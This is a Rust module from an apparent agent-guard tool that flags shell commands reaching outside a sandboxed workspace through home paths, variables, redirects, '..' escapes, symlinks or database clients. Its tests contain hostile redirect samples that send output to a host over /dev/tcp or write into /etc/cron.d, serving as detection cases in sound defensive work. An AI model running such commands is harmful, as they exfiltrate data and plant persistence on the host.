//! Commands that name something outside the workspace. The sandbox would
//! refuse the effect, but a command aimed at home, credentials, Guard's own
//! state or another directory is not workspace work: it keeps the review or
//! denial the evaluator gives it instead of failing quietly in the sandbox.

use crate::CommandSegmentV1;
use std::path::{Component, Path, PathBuf};

/// Guard's own command line manages state outside any workspace.
const GUARD_CLIS: &[&str] = &["hol-guard", "guard"];

/// Database clients change a server outside any workspace, even over a local
/// socket: `psql -c 'drop table t'` is no workspace work the sandbox could keep.
const DATABASE_CLIENTS: &[&str] = &[
    "psql",
    "pg_dump",
    "pg_dumpall",
    "pg_restore",
    "mysql",
    "mariadb",
    "mysqldump",
    "sqlcmd",
    "redis-cli",
    "mongo",
    "mongosh",
    "cqlsh",
];

/// Guard's safety guide, which its managed agent instructions tell agents to
/// read first. The sandbox launcher copies this one file into the private home
/// the sandboxed shell sees, so the unquoted literal expands to the same text
/// there. Any other home path, including one that walks out of
/// `.hol-support`, still reaches outside.
const SAFETY_GUIDE: &str = "~/.hol-support/SAFETY.md";

/// Programs that only print the guide they are given.
const GUIDE_READERS: &[&str] = &["cat", "head", "tail", "sed", "nl", "wc"];

/// Devices every sandbox profile offers.
const DEVICES: &[&str] = &[
    "/dev/null",
    "/dev/stdin",
    "/dev/stdout",
    "/dev/stderr",
    "/dev/tty",
];

/// What the launcher settles about a segment before its reach is read.
pub(super) struct Settled<'a> {
    /// Nothing in the command rebinds `TMPDIR`, so each `$TMPDIR` the shell
    /// expands is the one the sandbox launcher sets.
    pub(super) temp_fixed: bool,
    /// Nothing in the command rebinds `HOME`, so `~` is the private home the
    /// launcher seeds with the safety guide.
    pub(super) home_fixed: bool,
    /// The operands the sandbox may read outside the workspace: an outside
    /// script and the data files it is handed. A redirect is let through only
    /// where it reads one of them as standard input.
    pub(super) granted: &'a [&'a str],
    /// The named files the sandbox may read, each as written and resolved.
    /// They excuse an operand, never a redirect.
    pub(super) granted_reads: &'a [(String, PathBuf)],
}

/// `below` is how many directories down from the workspace root every shell
/// that could run this segment stands, so that many leading parent steps in a
/// relative path still land inside it.
pub(super) fn reaches_outside(
    segment: &CommandSegmentV1,
    name: &str,
    workspace: &Path,
    settled: &Settled<'_>,
    below: usize,
) -> bool {
    let &Settled {
        temp_fixed,
        home_fixed,
        granted,
        granted_reads,
    } = settled;
    if GUARD_CLIS.contains(&name) || DATABASE_CLIENTS.contains(&name) {
        crate::pretool::screen_trace::step("wc_reach:82");
        return true;
    }
    // A variable or home path the sandbox would resolve differently. Redirect
    // targets appear only in the segment text.
    let fixed_expansions = identity_expansions_only(segment, name)
        || crate::pretool::screen_trace::step("wc_reach:87") || exit_status_expansions_only(&segment.text)
        || crate::pretool::screen_trace::step("wc_reach:88") || arithmetic_expansions_only(&segment.text)
        || crate::pretool::screen_trace::step("wc_reach:89") || (temp_fixed && private_temp_expansions_only(&segment.text));
    let guide = home_fixed && GUIDE_READERS.contains(&name);
    if (expands_variable(&segment.text, name) && !fixed_expansions)
        || crate::pretool::screen_trace::step("wc_reach:92") || segment.text.split_whitespace().any(|word| {
            // Only the bare word expands; a quoted or redirected guide does not.
            !(guide && word == SAFETY_GUIDE)
                && word
                    .trim_start_matches(['>', '<', '&', '|', '"', '\'', '='])
                    .starts_with('~')
        })
    {
        crate::pretool::screen_trace::step("wc_reach:100");
        return true;
    }
    let inputs = super::script_data::input_sources(&segment.text);
    if redirect_targets(&segment.text).any(|target| {
        !(granted.contains(&target) && inputs.contains(&target))
            && outside_from(target, name, workspace, below)
    }) {
        crate::pretool::screen_trace::step("wc_reach:107");
        return true;
    }
    // A proven stdin-only filter is handed the previous step's output, so its
    // operands are patterns and counts rather than paths. Reading one as a
    // path put `ls -R . | grep -v .git` outside the workspace. The same word
    // has to be inert for that to hold: an environment prefix, a wrapper or
    // shell syntax inside a word can still name a file this would then skip.
    if crate::pretool::segment_proof::stdin_filter_segment(segment)
        && crate::pretool::filter_pattern_text::maskable_filter_segment(segment)
    {
        return false;
    }
    // A name pattern is matched against what the walk finds and never opened,
    // so `-not -path './.git/*'` or `--exclude-dir=.git` reaches nothing.
    name_patterns::opened(name, &segment.arguments).any(|argument| {
        if granted.contains(&argument) || (guide && argument == SAFETY_GUIDE) {
            return false;
        }
        let value = match argument.split_once('=') {
            Some((option, value)) if option.starts_with('-') => value,
            _ if argument.starts_with('-') => return false,
            _ => argument,
        };
        !granted.contains(&value)
            && !granted_reads.iter().any(|(written, _)| written == value)
            && !system_reads::readable(name, value)
            && outside_from(value, name, workspace, below)
    })
}

/// Commit identity settings. Git records their values in the commit it writes
/// and starts nothing by them.
const IDENTITY_KEYS: &[&str] = &[
    "user.name",
    "user.email",
    "author.name",
    "author.email",
    "committer.name",
    "committer.email",
];

/// Whether every `$` in a Git segment is a double-quoted variable that sets a
/// `-c` commit identity before the subcommand, as in
/// `git -c user.name="${USER:-dev}" commit`. The quotes keep the expansion
/// one word, and Git only writes it into the commit, so it names no path the
/// sandbox would resolve differently. Any other key, an unquoted or
/// command-substituting expansion, or a `$` anywhere else keeps the refusal.
fn identity_expansions_only(segment: &CommandSegmentV1, name: &str) -> bool {
    if name != "git" || segment.text.contains('`') {
        return false;
    }
    // Every `$` in the text must expand, so a single-quoted or escaped one in
    // an identity value cannot stand in for an expansion elsewhere, such as a
    // redirect target.
    let Some(expansions) = quoted_expansions(&segment.text)
        .filter(|expansions| *expansions == segment.text.matches('$').count())
    else {
        return false;
    };
    let mut identity = 0usize;
    let mut global = true;
    let mut arguments = segment.arguments.iter();
    while let Some(argument) = arguments.next() {
        if global && argument == "-c" {
            let Some(setting) = arguments.next() else {
                return false;
            };
            if setting.contains('$') {
                let key = setting
                    .split_once('=')
                    .map(|(key, _)| key.to_ascii_lowercase());
                if !key.is_some_and(|key| IDENTITY_KEYS.contains(&key.as_str())) {
                    return false;
                }
                identity += setting.matches('$').count();
            }
            continue;
        }
        global &= argument.starts_with('-');
        if argument.contains('$') {
            return false;
        }
    }
    expansions > 0 && expansions == identity
}

/// `${TMPDIR:-/tmp}` without its `$`.
pub(in crate::pretool) const PRIVATE_TEMP_WITH_FALLBACK: &str = "{TMPDIR:-/tmp}";

/// Whether every `$` in `text` is a `$TMPDIR`, `${TMPDIR}` or
/// `${TMPDIR:-/tmp}` the shell expands. The sandbox launches its shell with
/// `TMPDIR` set to the run's private temporary directory, so such a path
/// names the sandbox's own scratch space rather than a host directory, and
/// the `/tmp` fallback is never used there.
pub(in crate::pretool) fn private_temp_expansions_only(text: &str) -> bool {
    let characters: Vec<char> = text.chars().collect();
    let (mut single, mut double, mut count, mut index) = (false, false, 0usize, 0usize);
    while let Some(&current) = characters.get(index) {
        index += 1;
        match current {
            '\\' if !single => index += 1,
            '\'' if !double => single = !single,
            '"' if !single => double = !double,
            '`' if !single => return false,
            '$' if !single => {
                let rest: String = characters[index..].iter().take(14).collect();
                let length = if rest.starts_with(PRIVATE_TEMP_WITH_FALLBACK) {
                    PRIVATE_TEMP_WITH_FALLBACK.len()
                } else if rest.starts_with("{TMPDIR}") {
                    8
                } else if rest.starts_with("TMPDIR")
                    && !rest
                        .chars()
                        .nth(6)
                        .is_some_and(|c| c.is_ascii_alphanumeric() || c == '_')
                {
                    6
                } else {
                    return false;
                };
                index += length;
                count += 1;
            }
            _ => {}
        }
    }
    count > 0 && count == text.matches('$').count()
}

/// Whether every `$` in `text` is a `$?` the shell expands. The previous
/// step's exit status is a decimal number, so it names no path the sandbox
/// would resolve differently, as in `test -d out; printf 'out=%s\n' "$?"`.
/// `${PIPESTATUS[0]}`, the status of a pipeline's first stage, is that same
/// number wherever the sink's shell reads it ([`dollar::pipestatus_first_stage`]).
fn exit_status_expansions_only(text: &str) -> bool {
    let characters: Vec<char> = text.chars().collect();
    let (mut single, mut double, mut count, mut index) = (false, false, 0usize, 0usize);
    while let Some(&current) = characters.get(index) {
        index += 1;
        match current {
            '\\' if !single => index += 1,
            '\'' if !double => single = !single,
            '"' if !single => double = !double,
            '`' if !single => return false,
            '$' if !single => {
                if characters.get(index) == Some(&'?') {
                    index += 1;
                } else if let Some(length) = dollar::pipestatus_first_stage(&characters[index..]) {
                    index += length;
                } else {
                    return false;
                }
                count += 1;
            }
            _ => {}
        }
    }
    count > 0 && count == text.matches('$').count()
}

/// Whether every `$` in `text` is an arithmetic expansion the shell works
/// out itself. `$(( ))` evaluates to a number, so `make -j$((2 * 2)) build`
/// names no path and reads no value the sandbox would resolve differently.
/// `arithmetic_close` refuses a body that quotes, substitutes a command or
/// opens a ksh command expansion, so only plain arithmetic reaches here; a
/// `$NAME` inside the body is a number too and is counted with it.
fn arithmetic_expansions_only(text: &str) -> bool {
    let characters: Vec<char> = text.chars().collect();
    let (mut single, mut double, mut count, mut index) = (false, false, 0usize, 0usize);
    while let Some(&current) = characters.get(index) {
        index += 1;
        match current {
            '\\' if !single => index += 1,
            '\'' if !double => single = !single,
            '"' if !single => double = !double,
            '`' if !single => return false,
            '$' if !single => {
                let Some(close) = crate::parser_segments::arithmetic_close(&characters, index - 1)
                else {
                    return false;
                };
                count += characters[index - 1..=close]
                    .iter()
                    .filter(|character| **character == '$')
                    .count();
                index = close + 1;
            }
            _ => {}
        }
    }
    count > 0 && count == text.matches('$').count()
}

/// Whether `text` names `TMPDIR` anywhere other than in a `$TMPDIR` or
/// `${TMPDIR}` expansion, as an assignment, `export` or `unset` would.
pub(in crate::pretool) fn rebinds_private_temp(text: &str) -> bool {
    text.match_indices("TMPDIR")
        .any(|(at, _)| !(text[..at].ends_with('$') || text[..at].ends_with("${")))
}

/// The number of `$` expansions the shell performs in `text` when each is a
/// plain `$NAME`, `${NAME}`, `${NAME-word}` or `${NAME:-word}` with a literal
/// word, inside double quotes; `None` for any other expansion.
fn quoted_expansions(text: &str) -> Option<usize> {
    let characters: Vec<char> = text.chars().collect();
    let (mut single, mut double, mut count, mut index) = (false, false, 0usize, 0usize);
    while let Some(&current) = characters.get(index) {
        index += 1;
        match current {
            '\\' if !single => index += 1,
            '\'' if !double => single = !single,
            '"' if !single => double = !double,
            '$' if !single => {
                if !double {
                    crate::pretool::screen_trace::step("wc_reach:321");
                    return None;
                }
                index = expansion_end(&characters, index)?;
                count += 1;
            }
            _ => {}
        }
    }
    Some(count)
}

/// The index after a variable expansion whose name starts at `start`.
fn expansion_end(characters: &[char], start: usize) -> Option<usize> {
    let braced = characters.get(start) == Some(&'{');
    let mut index = start + usize::from(braced);
    let name_start = index;
    while characters
        .get(index)
        .is_some_and(|c| c.is_ascii_alphanumeric() || *c == '_')
    {
        index += 1;
    }
    if index == name_start || characters[name_start].is_ascii_digit() {
        crate::pretool::screen_trace::step("wc_reach:344");
        return None;
    }
    if !braced {
        return Some(index);
    }
    if characters.get(index) == Some(&':') {
        index += 1;
        if characters.get(index) != Some(&'-') {
            crate::pretool::screen_trace::step("wc_reach:352");
            return None;
        }
    }
    if characters.get(index) == Some(&'-') {
        index += 1;
        while characters
            .get(index)
            .is_some_and(|c| c.is_ascii_alphanumeric() || matches!(*c, '.' | '_' | '@' | '+' | '-'))
        {
            index += 1;
        }
    }
    (characters.get(index) == Some(&'}')).then_some(index + 1)
}

/// Redirect targets live only in the segment text: `> out`, `2>>log`, `&>x`.
///
/// A redirect glued to an operand, as in `out/>/dev/tcp/host/443`, still
/// opens its target, and one word can carry several: `b>x>/etc/cron.d/job`
/// opens `x` and then `/etc/cron.d/job`. Each target ends at the next operator.
pub(super) fn redirect_targets(text: &str) -> impl Iterator<Item = &str> {
    let mut words = text.split_whitespace();
    let mut rest = "";
    std::iter::from_fn(move || loop {
        if rest.is_empty() {
            rest = words.next()?;
        }
        let Some(at) = rest.find(['>', '<']) else {
            rest = "";
            continue;
        };
        let after = rest[at..].trim_start_matches(['>', '<', '|', '&']);
        // An operator that ends the word takes the next word as its target.
        let word = if after.is_empty() {
            words.next().unwrap_or_default()
        } else {
            after
        };
        let (target, tail) = word.split_at(word.find(['>', '<']).unwrap_or(word.len()));
        rest = tail;
        return Some(target.trim_matches(['"', '\'']));
    })
}

pub(super) fn outside(value: &str, name: &str, workspace: &Path) -> bool {
    outside_from(value, name, workspace, 0)
}

/// `below` is the directory depth the running shell stands at under the
/// workspace root. A relative path spends one of those steps per leading
/// `..`, so `cmake ..` run from `build/` still names the root. A caller that
/// cannot prove the directory passes zero, which is the root's own depth.
pub(super) fn outside_from(value: &str, name: &str, workspace: &Path, below: usize) -> bool {
    let path = Path::new(value);
    if value.starts_with('~') {
        crate::pretool::screen_trace::step("wc_reach:407");
        return true;
    }
    // Git metadata belongs to `git`; another tool writing hooks or config
    // there is the attack the write-denied paths stand for.
    if name != "git"
        && path
            .components()
            .any(|component| component.as_os_str() == ".git")
    {
        crate::pretool::screen_trace::step("wc_reach:416");
        return true;
    }
    if path.is_absolute() {
        // Only a path whose top directory exists names the file system; a
        // pattern such as `/api/v1` does not.
        let top = path.components().nth(1);
        let names_file_system = top
            .is_some_and(|top| Path::new("/").join(top.as_os_str()).exists())
            || crate::pretool::screen_trace::step("wc_reach:424") || home_paths::names_a_home_file(path);
        return names_file_system
            && !inside_workspace(path, workspace)
            && !through_root_link(path, workspace)
            && !DEVICES.contains(&value);
    }
    let mut depth = below;
    path.components().any(|component| match component {
        Component::ParentDir => match depth.checked_sub(1) {
            Some(up) => {
                depth = up;
                false
            }
            None => true,
        },
        Component::Normal(_) => {
            depth += 1;
            false
        }
        _ => false,
    })
}

/// Whether an absolute path still stands inside the workspace once the shell
/// has walked its `..` steps. `Path::starts_with` compares components, so
/// `<workspace>/../secrets` starts with the workspace although it names a
/// directory beside it; the sandbox resolves the path and refuses the effect,
/// which is the quiet failure this module exists to replace with a review.
/// The walk is the shell's own, not the file system's: a `..` after a symlink
/// to another directory lands elsewhere, and such a path keeps the review it
/// would have had before the link was followed.
fn inside_workspace(path: &Path, workspace: &Path) -> bool {
    let mut walked = PathBuf::new();
    for component in path.components() {
        match component {
            Component::ParentDir => {
                if walks_past_a_link(&walked) || !walked.pop() {
                    return false;
                }
            }
            Component::CurDir => {}
            other => walked.push(other.as_os_str()),
        }
    }
    walked.starts_with(workspace)
}

/// Whether the directory a `..` step leaves is a link. The step lands in the
/// link's target, so the walk below it describes another place on the file
/// system and the path keeps its review. A directory that is absent is not a
/// link: a path the command would itself create still walks by its spelling.
fn walks_past_a_link(walked: &Path) -> bool {
    std::fs::symlink_metadata(walked).is_ok_and(|entry| entry.file_type().is_symlink())
}

/// On macOS `/tmp` and `/var` are fixed root links into `/private`, so
/// `$TMPDIR` spells a worktree there as `/var/folders/…` while its canonical
/// workspace is `/private/var/folders/…`.
pub(super) fn through_root_link(path: &Path, workspace: &Path) -> bool {
    cfg!(target_os = "macos")
        && (path.starts_with("/var") || path.starts_with("/tmp"))
        && !path
            .components()
            .any(|component| component == Component::ParentDir)
        && Path::new("/private")
            .join(path.strip_prefix("/").unwrap_or(path))
            .starts_with(workspace)
}

#[path = "workspace_contained_dollar.rs"]
mod dollar;
pub(in crate::pretool) use dollar::{
    expands_variable, pipestatus_first_stage as first_stage_status,
};

#[path = "workspace_contained_name_patterns.rs"]
mod name_patterns;

#[path = "workspace_contained_home_paths.rs"]
mod home_paths;

#[path = "workspace_contained_system_reads.rs"]
mod system_reads;

#[cfg(test)]
#[path = "workspace_contained_reach_prefix_tests.rs"]
mod workspace_prefix_tests;

#[cfg(test)]
#[path = "workspace_contained_identity_tests.rs"]
mod identity_tests;

#[cfg(test)]
mod redirect_target_tests {
    use super::redirect_targets;

    fn targets(text: &str) -> Vec<&str> {
        redirect_targets(text).collect()
    }

    #[test]
    fn every_glued_redirect_names_its_own_target() {
        assert_eq!(
            targets("cp a b>x>/etc/cron.d/job"),
            ["x", "/etc/cron.d/job"]
        );
        assert_eq!(
            targets("rsync -a src/ dist/>log>/dev/tcp/host/443"),
            ["log", "/dev/tcp/host/443"]
        );
        assert_eq!(
            targets("rsync -a src/ fresh/>/dev/tcp/example.com/443"),
            ["/dev/tcp/example.com/443"]
        );
        assert_eq!(targets("echo hi > out 2>&1"), ["out", "1"]);
        assert_eq!(targets("sort <in >>'log'"), ["in", "log"]);
        assert!(targets("cargo build --release").is_empty());
    }
}

#[cfg(test)]
mod arithmetic_expansion_tests {
    use super::arithmetic_expansions_only;

    #[test]
    fn only_arithmetic_counts_as_a_fixed_expansion() {
        assert!(arithmetic_expansions_only("make -j$((2 * 2)) build"));
        assert!(arithmetic_expansions_only(
            "head -n $((10 * $COUNT)) notes.md"
        ));
        assert!(arithmetic_expansions_only("sleep \"$(( (1 + 1) * 2 ))\""));
        assert!(!arithmetic_expansions_only("make -j$NPROC build"));
        assert!(!arithmetic_expansions_only("make -j$(nproc) build"));
        assert!(!arithmetic_expansions_only("make -j$((`nproc`)) build"));
        assert!(!arithmetic_expansions_only("make build"));
    }
}
